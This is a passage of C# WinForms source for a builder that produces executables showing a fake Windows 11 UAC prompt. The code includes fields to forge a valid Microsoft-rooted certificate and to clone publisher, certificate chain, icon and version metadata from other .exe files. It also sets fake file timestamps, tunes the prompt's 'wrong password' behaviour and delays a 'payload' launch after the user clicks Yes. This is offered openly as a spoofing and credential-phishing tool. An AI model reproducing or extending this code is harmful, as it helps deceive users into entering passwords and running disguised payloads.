        txtCertValidFrom.Text = "4/16/2026";
        txtCertValidFrom.Location = new Point(10, by);
        txtCertValidFrom.Size = new Size(halfW, 26);
        txtCertValidFrom.Font = new Font("Segoe UI", 10);
        pnlCertBody.Controls.Add(WrapBordered(txtCertValidFrom, new Padding(6, 4, 6, 3)));

        txtCertValidTo = new TextBox();
        txtCertValidTo.Text = "10/17/2026";
        txtCertValidTo.Location = new Point(10 + halfW + 14, by);
        txtCertValidTo.Size = new Size(halfW, 26);
        txtCertValidTo.Font = new Font("Segoe UI", 10);
        pnlCertBody.Controls.Add(WrapBordered(txtCertValidTo, new Padding(6, 4, 6, 3)));
        by += 32;

        txtCertRootCa = AddTextField(pnlCertBody, "Główny urząd certyfikacji (Ścieżka certyfikacji — korzeń):", "Microsoft Root Certificate Authority 2010", W, ref by,
            "Root Certification Authority (Certification Path — root):");
        txtCertStatus = AddTextField(pnlCertBody, "Stan certyfikatu (Ścieżka certyfikacji):", "Ten certyfikat jest prawidłowy.", W, ref by,
            "Certificate status (Certification Path):");

        Label lblPurp = new Label();
        lblPurp.Text = "Ten certyfikat jest przeznaczony do (podpunkty na karcie Ogólne):";
        lblPurp.Location = new Point(10, by);
        lblPurp.AutoSize = true;
        lblPurp.Font = new Font("Segoe UI", 9);
        pnlCertBody.Controls.Add(lblPurp);
        RegText(lblPurp, "Ten certyfikat jest przeznaczony do (podpunkty na karcie Ogólne):", "Certificate intended purposes (General tab list):");
        by += 20;

        lstCertPurposes = new ListBox();
        lstCertPurposes.Location = new Point(10, by);
        lstCertPurposes.Size = new Size(W, 64);
        lstCertPurposes.Font = new Font("Segoe UI", 9.5f);
        lstCertPurposes.Items.Add("Weryfikacja sprzętowych sterowników systemu Windows");
        pnlCertBody.Controls.Add(WrapBordered(lstCertPurposes, new Padding(2)));
        by += 70;

        txtCertPurposeAdd = new TextBox();
        txtCertPurposeAdd.Location = new Point(10, by);
        txtCertPurposeAdd.Size = new Size(W - 190, 26);
        txtCertPurposeAdd.Font = new Font("Segoe UI", 9.5f);
        pnlCertBody.Controls.Add(WrapBordered(txtCertPurposeAdd, new Padding(6, 4, 6, 3)));

        Button btnAddPurp = new Button();
        btnAddPurp.Text = "Dodaj podpunkt";
        btnAddPurp.Location = new Point(10 + W - 184, by - 1);
        btnAddPurp.Size = new Size(100, 28);
        btnAddPurp.Click += delegate(object s, EventArgs ev)
        {
            string val = txtCertPurposeAdd.Text.Trim();
            if (!string.IsNullOrEmpty(val))
            {
                lstCertPurposes.Items.Add(val);
                txtCertPurposeAdd.Text = "";
            }
        };
        pnlCertBody.Controls.Add(btnAddPurp);
        RegText(btnAddPurp, "Dodaj podpunkt", "Add item");

        Button btnRemPurp = new Button();
        btnRemPurp.Text = "Usuń";
        btnRemPurp.Location = new Point(10 + W - 78, by - 1);
        btnRemPurp.Size = new Size(78, 28);
        btnRemPurp.Click += delegate(object s, EventArgs ev)
        {
            if (lstCertPurposes.SelectedIndex >= 0)
                lstCertPurposes.Items.RemoveAt(lstCertPurposes.SelectedIndex);
        };
        pnlCertBody.Controls.Add(btnRemPurp);
        RegText(btnRemPurp, "Usuń", "Remove");
        by += 40;

        // ── SEKCJA 2: KARTA "SZCZEGÓŁY" (EDYCJA WSZYSTKICH 19 PÓL) ──
        Label lblSec2 = new Label();
        lblSec2.Text = "KARTA 'SZCZEGÓŁY' (kliknij pole po lewej, aby zmienić wartość)";
        lblSec2.Location = new Point(10, by);
        lblSec2.AutoSize = true;
        lblSec2.Font = new Font("Segoe UI", 9.5f, FontStyle.Bold);
        lblSec2.ForeColor = Color.FromArgb(0, 103, 192);
        lblSec2.Tag = "accent";
        pnlCertBody.Controls.Add(lblSec2);
        RegText(lblSec2, "KARTA 'SZCZEGÓŁY' (kliknij pole po lewej, aby zmienić wartość)", "'DETAILS' TAB (select a field on the left to edit)");
        by += 24;

        certDetailRows = CreateDefaultCertRows();
        certDetailsModified = false;

        int listW = 216;
        int editX = 10 + listW + 12;
        int editW = W - listW - 12;
        int boxH  = 258;

        lstCertDetails = new ListBox();
        lstCertDetails.Location = new Point(10, by);
        lstCertDetails.Size = new Size(listW, boxH);
        lstCertDetails.Font = new Font("Segoe UI", 9);
        pnlCertBody.Controls.Add(WrapBordered(lstCertDetails, new Padding(2)));

        Label lblDF = new Label();
        lblDF.Text = "Nazwa pola:";
        lblDF.Location = new Point(editX, by);
        lblDF.AutoSize = true;
        lblDF.Font = new Font("Segoe UI", 9);
        pnlCertBody.Controls.Add(lblDF);
        RegText(lblDF, "Nazwa pola:", "Field name:");

        txtDetField = new TextBox();
        txtDetField.Location = new Point(editX, by + 18);
        txtDetField.Size = new Size(editW, 24);
        txtDetField.Font = new Font("Segoe UI", 9.5f);
        pnlCertBody.Controls.Add(WrapBordered(txtDetField, new Padding(6, 3, 6, 2)));

        Label lblDV = new Label();
        lblDV.Text = "Wartość w tabeli:";
        lblDV.Location = new Point(editX, by + 48);
        lblDV.AutoSize = true;
        lblDV.Font = new Font("Segoe UI", 9);
        pnlCertBody.Controls.Add(lblDV);
        RegText(lblDV, "Wartość w tabeli:", "Table value:");

        txtDetValue = new TextBox();
        txtDetValue.Location = new Point(editX, by + 66);
        txtDetValue.Size = new Size(editW, 24);
        txtDetValue.Font = new Font("Segoe UI", 9.5f);
        pnlCertBody.Controls.Add(WrapBordered(txtDetValue, new Padding(6, 3, 6, 2)));

        Label lblDFull = new Label();
        lblDFull.Text = "Pełny opis w dolnym oknie:";
        lblDFull.Location = new Point(editX, by + 96);
        lblDFull.AutoSize = true;
        lblDFull.Font = new Font("Segoe UI", 9);
        pnlCertBody.Controls.Add(lblDFull);
        RegText(lblDFull, "Pełny opis w dolnym oknie:", "Full text in bottom panel:");

        txtDetFull = new TextBox();
        txtDetFull.Location = new Point(editX, by + 114);
        txtDetFull.Size = new Size(editW, boxH - 114);
        txtDetFull.Multiline = true;
        txtDetFull.ScrollBars = ScrollBars.Vertical;
        txtDetFull.Font = new Font("Segoe UI", 9);
        pnlCertBody.Controls.Add(WrapBordered(txtDetFull, new Padding(4, 3, 2, 3)));

        by += boxH + 8;

        Action refreshListNames = delegate()
        {
            int prev = lstCertDetails.SelectedIndex;
            lstCertDetails.Items.Clear();
            for (int i = 0; i < certDetailRows.Count; i++)
                lstCertDetails.Items.Add((i + 1) + ". " + certDetailRows[i][2]);
            if (prev >= 0 && prev < lstCertDetails.Items.Count)
                lstCertDetails.SelectedIndex = prev;
            else if (lstCertDetails.Items.Count > 0)
                lstCertDetails.SelectedIndex = 0;
        };

        Action loadSelectedDetailRow = delegate()
        {
            int idx = lstCertDetails.SelectedIndex;
            if (idx < 0 || idx >= certDetailRows.Count) return;
            isLoadingCertRow = true;
            try
            {
                txtDetField.Text = certDetailRows[idx][2];
                txtDetValue.Text = certDetailRows[idx][3];
                txtDetFull.Text  = certDetailRows[idx][4];
            }
            finally { isLoadingCertRow = false; }
        };

        refreshListNames();
        loadSelectedDetailRow();
        refreshCertUiAction = delegate()
        {
            refreshListNames();
            loadSelectedDetailRow();
        };

        lstCertDetails.SelectedIndexChanged += delegate(object s, EventArgs ev)
        {
            loadSelectedDetailRow();
        };

        EventHandler onDetailTextEdit = delegate(object s, EventArgs ev)
        {
            if (isLoadingCertRow) return;
            int idx = lstCertDetails.SelectedIndex;
            if (idx < 0 || idx >= certDetailRows.Count) return;
            certDetailRows[idx][2] = txtDetField.Text;
            certDetailRows[idx][3] = txtDetValue.Text;
            certDetailRows[idx][4] = txtDetFull.Text;
            certDetailsModified = true;
            if (s == txtDetField)
            {
                isLoadingCertRow = true;
                try { lstCertDetails.Items[idx] = (idx + 1) + ". " + txtDetField.Text; }
                finally { isLoadingCertRow = false; }
            }
        };
        txtDetField.TextChanged += onDetailTextEdit;
        txtDetValue.TextChanged += onDetailTextEdit;
        txtDetFull.TextChanged  += onDetailTextEdit;

        Button btnSyncFromGeneral = new Button();
        btnSyncFromGeneral.Text = "Przepisz Wystawcę/Podmiot z góry do Szczegółów";
        btnSyncFromGeneral.Location = new Point(10, by);
        btnSyncFromGeneral.Size = new Size(310, 28);
        btnSyncFromGeneral.Click += delegate(object s, EventArgs ev)
        {
            string iTo = txtCertIssuedTo.Text.Trim();
            string iBy = txtCertIssuedBy.Text.Trim();
            if (certDetailRows.Count > 7)
            {
                certDetailRows[4][3] = iBy;
                certDetailRows[4][4] = "CN = " + iBy;
                certDetailRows[7][3] = iTo;
                certDetailRows[7][4] = "CN = " + iTo;
                certDetailsModified = true;
                loadSelectedDetailRow();
            }
        };
        pnlCertBody.Controls.Add(btnSyncFromGeneral);
        RegText(btnSyncFromGeneral, "Przepisz Wystawcę/Podmiot z góry do Szczegółów", "Copy Issuer/Subject above into Details");

        Button btnResetCert = new Button();
        btnResetCert.Text = "Przywróć domyślne PowerShell";
        btnResetCert.Location = new Point(328, by);
        btnResetCert.Size = new Size(W - 318, 28);
        refreshCertDetailsUi = delegate()
        {
            try
            {
                refreshListNames();
                loadSelectedDetailRow();
            }
            catch { }
        };

        btnResetCert.Click += delegate(object s, EventArgs ev)
        {
            certDetailRows = CreateDefaultCertRows();
            certDetailsModified = false;
            clonedCertChainNodes = "";
            refreshListNames();
            loadSelectedDetailRow();
        };
        pnlCertBody.Controls.Add(btnResetCert);
        RegText(btnResetCert, "Przywróć domyślne PowerShell", "Reset to PowerShell defaults");
        by += 40;

        pnlCertBody.Height = by;
        content.Height = pnlCertBody.Bottom + 10;

        chkShowCertLink.CheckedChanged += delegate(object s, EventArgs ev)
        {
            try { pnlCertBody.Enabled = chkShowCertLink.Checked; } catch { }
        };
    }

    // ─── Budowanie zakładki WŁAŚCIWOŚCI (Wersja / Szczegóły pliku .exe) ─────
    static void BuildPropsTab(TabPage tab)
    {
        Panel scroll = new Panel();
        scroll.Dock = DockStyle.Fill;
        scroll.AutoScroll = true;
        scroll.BackColor = Color.White;
        tab.Controls.Add(scroll);

        int W = 560;
        Panel content = new Panel();
        content.Location = new Point(0, 0);
        content.Width = W + 24;
        content.BackColor = Color.White;
        scroll.Controls.Add(content);

        int y = 14;
        Label desc = new Label();
        desc.Text = "Metadane pliku .exe pokazywane w Eksploratorze Windows (dymek po najechaniu myszką\r\noraz okno Właściwości -> Szczegóły). Możesz wpisać je ręcznie albo wczytać z dowolnego .exe.";
        desc.Location = new Point(10, y);
        desc.Size = new Size(W, 38);
        desc.Font = new Font("Segoe UI", 9);
        desc.ForeColor = Color.FromArgb(90, 90, 90);
        desc.Tag = "muted";
        content.Controls.Add(desc);
        RegText(desc,
            "Metadane pliku .exe pokazywane w Eksploratorze Windows (dymek po najechaniu myszką\r\noraz okno Właściwości -> Szczegóły). Możesz wpisać je ręcznie albo wczytać z dowolnego .exe.",
            ".exe version metadata shown in Windows Explorer (hover tooltip and Properties -> Details).\r\nYou can fill fields manually or import them directly from any existing .exe.");
        y += 44;

        chkPropsEnabled = AddCheck(content, "Dołącz metadane pliku (Opis, Firma, Wersja — widoczne w dymku i Właściwościach)", true, W, ref y,
            "Embed file metadata (Description, Company, Version — shown in tooltip and Properties)");
        y += 4;

        Panel pnlPropsBody = new Panel();
        pnlPropsBody.Location = new Point(0, y);
        pnlPropsBody.Width = W + 24;
        pnlPropsBody.BackColor = Color.White;
        content.Controls.Add(pnlPropsBody);
        int py = 0;

        Button btnImportExeProps = new Button();
        btnImportExeProps.Text = "Wczytaj właściwości z pliku .exe...";
        btnImportExeProps.Location = new Point(10, py);
        btnImportExeProps.Size = new Size(270, 28);
        btnImportExeProps.Font = new Font("Segoe UI", 9);
        btnImportExeProps.Cursor = Cursors.Hand;
        RegText(btnImportExeProps, "Wczytaj właściwości z pliku .exe...", "Import properties from .exe file...");
        pnlPropsBody.Controls.Add(btnImportExeProps);

        Button btnClearProps = new Button();
        btnClearProps.Text = "Wyczyść pola";
        btnClearProps.Location = new Point(290, py);
        btnClearProps.Size = new Size(130, 28);
        btnClearProps.Font = new Font("Segoe UI", 9);
        btnClearProps.Cursor = Cursors.Hand;
        RegText(btnClearProps, "Wyczyść pola", "Clear fields");
        pnlPropsBody.Controls.Add(btnClearProps);
        py += 38;

        txtPropFileDesc = AddTextField(pnlPropsBody,
            "Opis pliku (File description — główny nagłówek dymka po najechaniu):",
            "", W, ref py,
            "File description (first line in Explorer hover tooltip):");

        txtPropCompany = AddTextField(pnlPropsBody,
            "Firma (Company — np. Apache Friends, Microsoft Corporation):",
            "", W, ref py,
            "Company (e.g. Apache Friends, Microsoft Corporation):");

        txtPropFileVersion = AddTextField(pnlPropsBody,
            "Wersja pliku (File version — np. 1.0.0.0):",
            "1.0.0.0", W, ref py,
            "File version (e.g. 1.0.0.0):");

        txtPropProductName = AddTextField(pnlPropsBody,
            "Nazwa produktu (Product name — zakładka Szczegóły):",
            "", W, ref py,
            "Product name (Properties -> Details):");

        txtPropProductVersion = AddTextField(pnlPropsBody,
            "Wersja produktu (Product version — np. 1.0.0.0 lub 8.3.37):",
            "1.0.0.0", W, ref py,
            "Product version (e.g. 1.0.0.0 or 8.3.37):");

        txtPropCopyright = AddTextField(pnlPropsBody,
            "Prawa autorskie (Copyright):",
            "", W, ref py,
            "Copyright:");

        txtPropComments = AddTextField(pnlPropsBody,
            "Komentarz / uwagi (Comments):",
            "", W, ref py,
            "Comments:");

        py += 4;
        chkPropSetDates = AddCheck(pnlPropsBody, "Ustaw własną datę utworzenia i modyfikacji pliku (widoczną w dymku)", false, W, ref py,
            "Set custom file creation and modified dates (shown in tooltip)");

        Panel pnlPropDates = new Panel();
        pnlPropDates.Location = new Point(0, py);
        pnlPropDates.Width = W + 24;
        pnlPropDates.BackColor = Color.White;
        pnlPropDates.Visible = false;
        pnlPropsBody.Controls.Add(pnlPropDates);
        int dy = 0;
        txtPropDateCreated = AddTextField(pnlPropDates,
            "Data utworzenia (YYYY-MM-DD HH:MM):",
            DateTime.Now.ToString("yyyy-MM-dd HH:mm"), W, ref dy,
            "Date created (YYYY-MM-DD HH:MM):");
        txtPropDateModified = AddTextField(pnlPropDates,
            "Data modyfikacji (YYYY-MM-DD HH:MM):",
            DateTime.Now.ToString("yyyy-MM-dd HH:mm"), W, ref dy,
            "Date modified (YYYY-MM-DD HH:MM):");
        pnlPropDates.Height = dy + 4;

        Action relayoutProps = delegate()
        {
            content.SuspendLayout();
            pnlPropDates.Visible = chkPropSetDates.Checked;
            pnlPropsBody.Height = chkPropSetDates.Checked ? (pnlPropDates.Bottom + 6) : (pnlPropDates.Top + 6);
            pnlPropsBody.Visible = chkPropsEnabled.Checked;
            content.Height = chkPropsEnabled.Checked ? (pnlPropsBody.Bottom + 10) : (pnlPropsBody.Top + 10);
            content.ResumeLayout(true);
        };
        relayoutProps();

        chkPropsEnabled.CheckedChanged += delegate(object s, EventArgs ev) { relayoutProps(); };
        chkPropSetDates.CheckedChanged += delegate(object s, EventArgs ev) { relayoutProps(); };

        btnImportExeProps.Click += delegate(object s, EventArgs ev)
        {
            try
            {
                using (OpenFileDialog ofd = new OpenFileDialog())
                {
                    ofd.Title = S("Wybierz .exe do odczytu metadanych", "Select .exe to import metadata from");
                    ofd.Filter = S("Programy (*.exe)|*.exe|Wszystkie pliki|*.*", "Executables (*.exe)|*.exe|All files|*.*");
                    if (ofd.ShowDialog() == DialogResult.OK && File.Exists(ofd.FileName))
                        ImportPropertiesFromExe(ofd.FileName);
                }
            } catch { }
        };

        btnClearProps.Click += delegate(object s, EventArgs ev)
        {
            txtPropFileDesc.Text = "";
            txtPropCompany.Text = "";
            txtPropFileVersion.Text = "1.0.0.0";
            txtPropProductName.Text = "";
            txtPropProductVersion.Text = "1.0.0.0";
            txtPropCopyright.Text = "";
            txtPropComments.Text = "";
            chkPropSetDates.Checked = false;
        };
    }

    // ─── Budowanie zakładki ZAAWANSOWANE ──────────────────────────────────────
    static void BuildAdvancedTab(TabPage tab)
    {
        Panel scroll = new Panel();
        scroll.Dock = DockStyle.Fill;
        scroll.AutoScroll = true;
        scroll.BackColor = Color.White;
        tab.Controls.Add(scroll);

        int W = 560;
        Panel content = new Panel();
        content.Location = new Point(0, 0);
        content.Width = W + 24;
        content.BackColor = Color.White;
        scroll.Controls.Add(content);

        int y = 14;

        Label lblCompHdr = new Label();
        lblCompHdr.Text = "SILNIK KOMPILATORA C# (CSC.EXE)";
        lblCompHdr.Location = new Point(10, y);
        lblCompHdr.AutoSize = true;
        lblCompHdr.Font = new Font("Segoe UI", 9.5f, FontStyle.Bold);
        lblCompHdr.ForeColor = Color.FromArgb(0, 103, 192);
        lblCompHdr.Tag = "accent";
        content.Controls.Add(lblCompHdr);
        RegText(lblCompHdr, "SILNIK KOMPILATORA C# (CSC.EXE)", "C# COMPILER ENGINE (CSC.EXE)");
        y += 22;

        cmbCompilerSource = AddCombo(content, "Używany kompilator C# do budowania plików .exe:",
            new string[] {
                "Systemowy z Windows (domyślnie)",
                "Wbudowany w program (wypakuj obok do folderu /kompilator i użyj)"
            }, 0, W, ref y,
            "C# compiler used to build .exe files:",
            new string[] {
                "Windows system compiler (default)",
                "Built-in compiler (extract to /kompilator folder beside app and use)"
            });
        cmbCompilerSource.SelectedIndexChanged += delegate(object s, EventArgs ev)
        {
            if (uiLangSwitching || switchingCompilerCombo) return;
            if (cmbCompilerSource.SelectedIndex == 1)
                SwitchToBuiltInCompiler(true);
            else
            {
                CSC = SYS_CSC;
                if (lblStatus != null)
                {
                    lblStatus.ForeColor = isUiDark ? Color.FromArgb(170, 170, 170) : Color.Gray;
                    lblStatus.Cursor = Cursors.Default;
                    lblStatus.Text = S("Ustawiono systemowy kompilator Windows (domyślnie).",
                                       "Switched to Windows system compiler (default).");
                }
            }
        };
        y += 8;

        Label desc = new Label();
        desc.Text = "USTAWIENIA AWARYJNE (fallback)\r\n\r\n"
            + "Używane TYLKO wtedy, gdy opcja 'Automatyczny' w zakładce Główne\r\n"
            + "nie może nic wykryć z systemu (np. zepsuty rejestr, dziwna wersja\r\n"
            + "Windows, brak klucza, problem z Culture). Program nie wywali się\r\n"
            + "— po prostu użyje wartości z tej zakładki.\r\n\r\n"
            + "Domyślnie: polski, jasny motyw, szary pas.";
        desc.Location = new Point(10, y);
        desc.Size = new Size(W, 150);
        desc.Font = new Font("Segoe UI", 10);
        desc.ForeColor = Color.FromArgb(70, 70, 70);
        content.Controls.Add(desc);
        RegText(desc,
            "USTAWIENIA AWARYJNE (fallback)\r\n\r\nUżywane TYLKO wtedy, gdy opcja 'Automatyczny' w zakładce Główne\r\nnie może nic wykryć z systemu (np. zepsuty rejestr, dziwna wersja\r\nWindows, brak klucza, problem z Culture). Program nie wywali się\r\n— po prostu użyje wartości z tej zakładki.\r\n\r\nDomyślnie: polski, jasny motyw, szary pas.",
            "FALLBACK SETTINGS (emergency defaults)\r\n\r\nUsed ONLY when 'Automatic' in the Main tab cannot detect settings\r\nfrom Windows (e.g. broken registry, unusual Windows build,\r\nmissing key, Culture error). The app will never crash — it\r\nsilently falls back to the options below.\r\n\r\nDefault: Polish, light theme, gray top banner.");
        y += 160;

        cmbFbLang = AddCombo(content, "Język gdy auto-wykrywanie się nie uda:",
            new string[] { "Polski", "Angielski (English)" }, 0, W, ref y,
            "Language if auto-detection fails:",
            new string[] { "Polish", "English" });

        cmbFbTheme = AddCombo(content, "Motyw gdy auto-wykrywanie się nie uda:",
            new string[] { "Jasny (light)", "Ciemny (dark)" }, 0, W, ref y,
            "Theme if auto-detection fails:",
            new string[] { "Light", "Dark" });

        cmbFbPayloadErr = AddCombo(content, "Gdy odpalanie programu po 'Tak' zawiedzie (błąd/wyjątek):",
            new string[] {
                "Zamknij program po cichu (ignoruj błąd — domyślne)",
                "Pokaż komunikat błędu przed zamknięciem"
            }, 0, W, ref y,
            "If launching program after 'Yes' fails (exception):",
            new string[] {
                "Exit silently (ignore error — default)",
                "Show error message before exiting"
            });

        cmbFbTopColor = AddCombo(content, "Kolor pasa gdy coś pójdzie nie tak:",
            new string[] {
                "Defaultowy (szary)",
                "Tylko gdy tryb wydawcy jest ustawiony na niezweryfikowany (żółty)",
                "Własny (HEX) — ustaw kolor poniżej"
            }, 0, W, ref y,
            "Banner color if something goes wrong:",
            new string[] {
                "Default (gray)",
                "Only when publisher mode is set to unverified (yellow)",
                "Custom (HEX) — set color below"
            });

        pnlFbCustomHex = new Panel();
        pnlFbCustomHex.Location = new Point(0, y);
        pnlFbCustomHex.Size = new Size(W + 24, 60);
        pnlFbCustomHex.BackColor = Color.White;
        pnlFbCustomHex.Visible = false;
        content.Controls.Add(pnlFbCustomHex);
        int fhy = 0;
        txtFbCustomTopHex = AddTextField(pnlFbCustomHex,
            "Własny kolor pasa awaryjny (HEX, np. #E7E7E7 lub #FFC107):",
            "#E7E7E7", W, ref fhy,
            "Custom fallback banner color (HEX, e.g. #E7E7E7 or #FFC107):");
        pnlFbCustomHex.Size = new Size(W + 24, fhy + 4);

        // ── GOTOWE PRESETY (na dole zakładki Zaawansowane) ──
        Panel pnlPresetsSection = new Panel();
        pnlPresetsSection.Location = new Point(0, y + 6);
        pnlPresetsSection.Width = W + 24;
        pnlPresetsSection.BackColor = Color.White;
        content.Controls.Add(pnlPresetsSection);

        int py = 8;
        Label lblPresetsHdr = new Label();
        lblPresetsHdr.Text = "GOTOWE PRESETY (wygląd i zachowanie okna UAC)";
        lblPresetsHdr.Location = new Point(10, py);
        lblPresetsHdr.AutoSize = true;
        lblPresetsHdr.Font = new Font("Segoe UI", 9.5f, FontStyle.Bold);
        lblPresetsHdr.ForeColor = Color.FromArgb(40, 40, 40);
        pnlPresetsSection.Controls.Add(lblPresetsHdr);
        RegText(lblPresetsHdr, "GOTOWE PRESETY (wygląd i zachowanie okna UAC)", "BUILT-IN PRESET (UAC window look & behavior)");
        py += 26;

        cmbUiPreset = AddCombo(pnlPresetsSection, "Aktywny preset:",
            new string[] {
                "Preset 2 (oryginalne UAC)"
            }, 0, W, ref py,
            "Active preset:",
            new string[] {
                "Preset 2 (original UAC)"
            });
        cmbUiPreset.Enabled = false;

        py += 4;
        Label detailsBox = new Label();
        detailsBox.Location = new Point(10, py);
        detailsBox.Size = new Size(W, 210);
        detailsBox.Font = new Font("Segoe UI", 9);
        detailsBox.ForeColor = Color.FromArgb(50, 50, 50);
        detailsBox.BackColor = Color.FromArgb(247, 249, 252);
        detailsBox.BorderStyle = BorderStyle.None;
        detailsBox.Padding = new Padding(10);
        detailsBox.Tag = "info_box";
        detailsBox.Paint += delegate(object s, PaintEventArgs pe)
        {
            Color brd = isUiDark ? Color.FromArgb(68, 76, 90) : Color.FromArgb(204, 214, 228);
            using (Pen p = new Pen(brd, 1))
                pe.Graphics.DrawRectangle(p, 0, 0, detailsBox.Width - 1, detailsBox.Height - 1);
        };
        pnlPresetsSection.Controls.Add(detailsBox);

        string presetPlDesc =
            "PRESET 2 (oryginalne UAC — JEDYNY / DOMYŚLNY):\r\n\r\n" +
            "• Wygląd i układ 1:1 z Win11: 3-liniowe pytanie dla niezweryfikowanego wydawcy, 'Lokalizacja programu:' nad 'Ukryj szczegóły', precyzyjne odstępy i dopasowana wysokość okna.\r\n" +
            "• Tryb jasny i ciemny: szary pasek przycisków (#F3F3F3, wys. 74 px) z białym 'Tak', pełny hover przycisków 'Tak'/'Nie'/'X'/linków, kafelki hover przy '×' i ikonie oka.\r\n" +
            "• Błędne hasło i 'Więcej opcji': ikona klucza vs ludzika, cienki scrollbar Win11 i zwarte odstępy.";
        string presetEnDesc =
            "PRESET 2 (original UAC — ONLY / DEFAULT):\r\n\r\n" +
            "• 1:1 Win11 look & layout: 3-line unverified publisher prompt, 'Program location:' above 'Hide details', pixel-accurate gaps, and tight dialog height.\r\n" +
            "• Light & dark mode: #F3F3F3 button bar (74 px) with white 'Yes', full hover states on 'Yes'/'No'/'X'/links, hover pills behind '×' and eye icon.\r\n" +
            "• Failed login & 'More choices': key vs person icons, thin Win11 scrollbar, and tight vertical spacing.";
        detailsBox.Text = presetPlDesc;
        RegText(detailsBox, presetPlDesc, presetEnDesc);

        pnlPresetsSection.Height = detailsBox.Bottom + 14;

        // ── TIMING (na samym dole zakładki Zaawansowane) ──
        Panel pnlTimingSection = new Panel();
        pnlTimingSection.Location = new Point(0, pnlPresetsSection.Bottom + 4);
        pnlTimingSection.Width = W + 24;
        pnlTimingSection.BackColor = Color.White;
        content.Controls.Add(pnlTimingSection);

        int ty = 8;
        Label lblTimingHdr = new Label();
        lblTimingHdr.Text = "TIMING (czas zniknięcia okna po złym haśle)";
        lblTimingHdr.Location = new Point(10, ty);
        lblTimingHdr.AutoSize = true;
        lblTimingHdr.Font = new Font("Segoe UI", 9.5f, FontStyle.Bold);
        lblTimingHdr.ForeColor = Color.FromArgb(40, 40, 40);
        pnlTimingSection.Controls.Add(lblTimingHdr);
        RegText(lblTimingHdr, "TIMING (czas zniknięcia okna po złym haśle)", "TIMING (blink and certificate delay)");
        ty += 26;

        cmbBlinkMode = AddCombo(pnlTimingSection, "Czas zniknięcia okna po złym haśle:",
            new string[] {
                "Domyślny (160 ms)",
                "Własny (ustaw wartość w milisekundach poniżej)"
            }, 0, W, ref ty,
            "Window hide duration on wrong password:",
            new string[] {
                "Default (160 ms)",
                "Custom (set milliseconds below)"
            });

        pnlBlinkCustom = new Panel();
        pnlBlinkCustom.Location = new Point(0, ty);
        pnlBlinkCustom.Size = new Size(W + 24, 64);
        pnlBlinkCustom.BackColor = Color.White;
        pnlBlinkCustom.Visible = false;
        pnlTimingSection.Controls.Add(pnlBlinkCustom);

        int by = 0;
        numBlinkMs = AddNumRange(pnlBlinkCustom, "Czas zniknięcia okna (ms — 0 = bez znikania):", 160, 0, 5000, W, ref by,
            "Window blink duration (ms — 0 = disabled):");
        pnlBlinkCustom.Size = new Size(W + 24, by + 6);

        cmbCertDelayMode = AddCombo(pnlTimingSection, "Opóźnienie otwarcia okna certyfikatu wydawcy:",
            new string[] {
                "Domyślny (220 ms)",
                "Własny (ustaw wartość w milisekundach poniżej)"
            }, 0, W, ref ty,
            "Publisher certificate dialog open delay:",
            new string[] {
                "Default (220 ms)",
                "Custom (set milliseconds below)"
            });

        pnlCertDelayCustom = new Panel();
        pnlCertDelayCustom.Location = new Point(0, ty);
        pnlCertDelayCustom.Size = new Size(W + 24, 64);
        pnlCertDelayCustom.BackColor = Color.White;
        pnlCertDelayCustom.Visible = false;
        pnlTimingSection.Controls.Add(pnlCertDelayCustom);

        int cdy = 0;
        numCertDelayMs = AddNumRange(pnlCertDelayCustom, "Opóźnienie otwarcia okna certyfikatu (ms — 0 = od razu):", 220, 0, 5000, W, ref cdy,
            "Certificate window open delay (ms — 0 = instant):");
        pnlCertDelayCustom.Size = new Size(W + 24, cdy + 6);

        pnlTimingExtra = new Panel();
        pnlTimingExtra.Location = new Point(0, pnlCertDelayCustom.Bottom + 4);
        pnlTimingExtra.Size = new Size(W + 24, 150);
        pnlTimingExtra.BackColor = Color.White;
        pnlTimingSection.Controls.Add(pnlTimingExtra);

        int ety = 0;
        numSoundDelayMs = AddNumRange(pnlTimingExtra, "Opóźnienie dźwięku UAC (ms — domyślnie 850):", 850, 0, 30000, W, ref ety,
            "UAC sound delay (ms — default 850):");
        numOpenDelayMs = AddNumRange(pnlTimingExtra, "Opóźnienie otwarcia programu (ms — domyślnie 0):", 0, 0, 30000, W, ref ety,
            "Program open delay (ms — default 0):");
        numCloseDelayMs = AddNumRange(pnlTimingExtra, "Opóźnienie zamknięcia programu (ms — domyślnie 0):", 0, 0, 30000, W, ref ety,
            "Program close delay (ms — default 0):");
        numAltF4DelayMs = AddNumRange(pnlTimingExtra, "Opóźnienie zamknięcia po Alt+F4 (ms — domyślnie 100):", 100, 0, 30000, W, ref ety,
            "Close delay after Alt+F4 (ms — default 100):");
        numDialogShowDelayMs = AddNumRange(pnlTimingExtra, "Opóźnienie pojawienia się okna UAC na tle (ms — domyślnie 0):", 0, 0, 30000, W, ref ety,
            "UAC dialog appearance delay on overlay (ms — default 0):");
        numLaunchDelayMs = AddNumRange(pnlTimingExtra, "Opóźnienie odpalenia programu po kliknięciu Tak (ms — domyślnie 0):", 0, 0, 30000, W, ref ety,
            "Payload launch delay after clicking Yes (ms — default 0):");
        numAutoCloseSec = AddNumRange(pnlTimingExtra, "Auto-zamknięcie po bezczynności (sekundy — 0 = wyłączone):", 0, 0, 3600, W, ref ety,
            "Auto-close on inactivity (seconds — 0 = disabled):");
        pnlTimingExtra.Size = new Size(W + 24, ety + 4);

        // ── KLONOWANIE Z PLIKU .EXE (na samym dole zakładki Zaawansowane) ──
        Panel pnlCloneSection = new Panel();
        pnlCloneSection.Location = new Point(0, pnlTimingSection.Bottom + 6);
        pnlCloneSection.Width = W + 24;
        pnlCloneSection.BackColor = Color.White;
        content.Controls.Add(pnlCloneSection);

        int cly = 8;
        Label lblCloneHdr = new Label();
        lblCloneHdr.Text = "KLONOWANIE Z PLIKU .EXE (szybkie uzupełnianie)";
        lblCloneHdr.Location = new Point(10, cly);
        lblCloneHdr.AutoSize = true;
        lblCloneHdr.Font = new Font("Segoe UI", 9.5f, FontStyle.Bold);
        lblCloneHdr.ForeColor = Color.FromArgb(40, 40, 40);
        pnlCloneSection.Controls.Add(lblCloneHdr);
        RegText(lblCloneHdr, "KLONOWANIE Z PLIKU .EXE (szybkie uzupełnianie)", "CLONE FROM .EXE FILE (quick autofill)");
        cly += 22;

        Label lblCloneDesc = new Label();
        lblCloneDesc.Text = "Pobiera nazwę programu, wydawcę (lub Nieznany), pełny certyfikat (wraz ze szczegółami i drzewkiem), pochodzenie pliku, ikonę .exe oraz właściwości.";
        lblCloneDesc.Location = new Point(10, cly);
        lblCloneDesc.Size = new Size(W, 34);
        lblCloneDesc.Font = new Font("Segoe UI", 8.5f);
        lblCloneDesc.ForeColor = Color.FromArgb(95, 95, 95);
